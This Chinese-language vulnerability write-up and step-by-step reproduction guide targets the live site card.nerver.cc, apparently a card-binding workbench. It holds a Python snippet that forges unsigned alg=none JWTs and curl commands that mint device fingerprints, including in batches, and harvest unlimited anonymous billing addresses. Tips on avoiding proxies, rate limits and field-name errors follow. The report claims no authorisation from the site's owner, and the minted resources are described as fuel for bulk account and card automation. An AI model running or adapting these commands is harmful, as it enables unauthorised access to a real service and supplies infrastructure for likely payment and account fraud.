# card.nerver.cc：指纹签发 / DE 账单地址接口零鉴权 + JWT 不验签

## 一句话结论
`POST /api/fingerprint/allocate`、`POST /api/fingerprint/allocate-batch`、`POST /api/address` 三个接口零鉴权可调用；且指纹接口只**解码** `access_token` 而不校验签名，`alg=none` 的空签名 JWT 只要 payload 里带一个 `chatgpt_account_id` 就能换到唯一 `fingerprint_id`。地址接口空体 `{}` 即可匿名无限次领取 US/DE 州账单地址。

## 前置条件
- 目标 `https://card.nerver.cc` 公网可达（HTTP/2）。
- 零账号、零 Cookie、零 Authorization、零 Token。
- 本机 `python3`（只用于离线拼 JWT，不需要任何密钥）。
- 全程 `curl --noproxy '*'` **直连**。这类站走平台代理常被改写响应/返回代理页，是本案最常见的假阴性来源。
- 请求间隔建议 ≥1s，避免把「同池缓存」误判成「按请求签发」。

## 步骤 0：离线构造 alg=none 的 JWT（空签名，但末尾的点必须保留）
```bash
python3 - <<'PY'
import base64, json
def b64(o):
    return base64.urlsafe_b64encode(
        json.dumps(o, separators=(',', ':')).encode()
    ).rstrip(b'=').decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {
    "chatgpt_account_id": "aaaaaaaa-1111-2222-3333-444444444444",   # 任意 UUID 即可
    "https://api.openai.com/profile": {"email": "probe@example.com"},
    "exp": 4102444800
}
print(b64(header) + "." + b64(payload) + ".")   # 结尾必须留空签名段
PY
```
把输出存成 `TOK1`。再造一个 `aid` 不同的 `TOK2` 用于对照。

## 步骤 1：单发指纹签发（主判据）
```bash
curl -sS -k --noproxy '*' -X POST 'https://card.nerver.cc/api/fingerprint/allocate' \
  -H 'Content-Type: application/json' \
  --data "{\"access_token\":\"$TOK1\"}"
```
**判据（三件事同时成立才算通过）**
1. `HTTP 200` 且 `ok: true`——`alg=none` 空签名没有被拒绝，说明服务端没走到验签；
2. 返回体含 `fingerprint_id`（16 位小写 hex，如 `45bec0fefe264fda`）与 `fingerprint` 描述串（chrome 版本 / Windows / 时区 / 分辨率 / 内存 / 硬件型号 / tls 版本 / region=US）；
3. 返回的 `account_id` 等于你 payload 里自己填的 `chatgpt_account_id`，证明身份完全由客户端声明、服务端未做来源校验。

**必须做的第二发**：用 `TOK2`（另一个 `chatgpt_account_id`）再打一次，应得到**不同**的 `fingerprint_id`。
- 不同 → 服务端确实按请求实时签发，不是缓存回显，「不验签」结论坐实；
- 相同 → 只能说明命中了缓存，**不能**证明按请求签发，需换 UA/参数再验，别急着下结论。

## 步骤 2：批量接口（同结论、可放大）
```bash
curl -sS -k --noproxy '*' -X POST 'https://card.nerver.cc/api/fingerprint/allocate-batch' \
  -H 'Content-Type: application/json' \
  --data "{\"accounts\":[
      {\"client_id\":\"c1\",\"access_token\":\"$TOK1\"},
      {\"client_id\":\"c2\",\"access_token\":\"$TOK2\"}
  ]}"
```
**判据**：`200` + `{"ok":true,"count":2,"items":[{"ok":true,"fingerprint_id":"..."},...]}`，两条 `client_id` 各自映射到**不同**的 `fingerprint_id`。
`client_id` 是纯客户端标签（可随便填，包括带空格的中文串），不做任何绑定校验。

## 步骤 3：匿名领取 DE 账单地址（无限次）
```bash
for i in 1 2 3; do
  curl -sS -k --noproxy '*' -X POST 'https://card.nerver.cc/api/address' \
    -H 'Content-Type: application/json' --data '{}'
  echo
done
```
**判据**：三次均 `200` + `{"ok":true,"billing":{"name":...,"line1":...,"city":...,"state":"DE","postal_code":"199xx","country":"US"}}`，且姓名 / 街道 / 邮编每次都不同。
- 若需要登录、或三次返回同一条地址 → 「匿名地址池」不成立（属于另一种实现，不算本条）。

## 判据速查（阳性 / 证伪）
| 观测 | 结论 |
|---|---|
| alg=none 空签名 → 200 `ok:true` + 新 `fingerprint_id` | 不验签 + 零鉴权成立 |
| alg=none → 401/签名错误 | 不成立，服务端验签正常 |
| 同 token 反复打 → 固定 `fingerprint_id` | 只能证明有缓存，换个 aid 再测 |
| 换 aid → 不同 `fingerprint_id` | 确认按请求签发 |
| `/api/address` 空体 200 且每次不同地址 | 匿名无限地址成立 |
| `/api/address` 401 或恒定一条 | 不成立 |

## 常见失败原因（排查顺序）
1. **走了代理**：得到 000 / TLS EOF / 代理错误页 / 响应被加壳 → 一律 `--noproxy '*'`，`requests` 用 `trust_env=False`。
2. **JWT 拼错**：必须是三段（两个点），`alg=none` 时末尾仍是 `header.payload.`；用了标准 base64（含 `+/=`）而非 urlsafe 无 padding 也可能被拒。
3. **payload 字段名错**：`chatgpt_account_id` 是唯一必需项；写成 `account_id` / `user_id` 会 4xx，错误文案可反推字段名。
4. **拿同一 token 反复请求**：容易把缓存回显误当签发结果，务必换 aid 对照。
5. **频率过高被限**：连续压测若出现 429/空回，先降速再判断，不要把限流当鉴权。

## 关联观测（同域，未升级为本条结论）
- `POST /api/card-bind/session` 同样无鉴权：空体返回 `{"ok":false,"error":"missing AT"}`，补 `access_token` + `plan` + 代理参数后进入真实出站（该链路的结论另案记录，本条不重复）。
- `GET /api/standalone-flow/task/{id}` 的 id 是 32 位 hex，随机抽样 1/100/1000 均 `task not found`，**不可枚举**——这条不是可利用面，别再投入时间。

## 影响与边界
- 实际影响：指纹（浏览器指纹 + TLS 指纹 + 区域）与 US/DE 账单地址这两类绑卡作业台的**核心资源**被完全公共化，任何人零成本批量铸造并接入自己的自动化流水线。前端 UI 本身就是卡片绑卡/提链作业台，等于是把作业台的资源层直接开在公网。
- 未观察到：任何 OpenAI / Stripe 账号侧数据泄露、任何后台管理权限、任何数据库访问。故严重度定 **medium**，不要按 high/critical 汇报。
- 验证纪律：只调用资源签发接口，不实际绑卡、不发起支付、不使用他人账号；批量接口取最小样本（2 条）即可证明放大能力。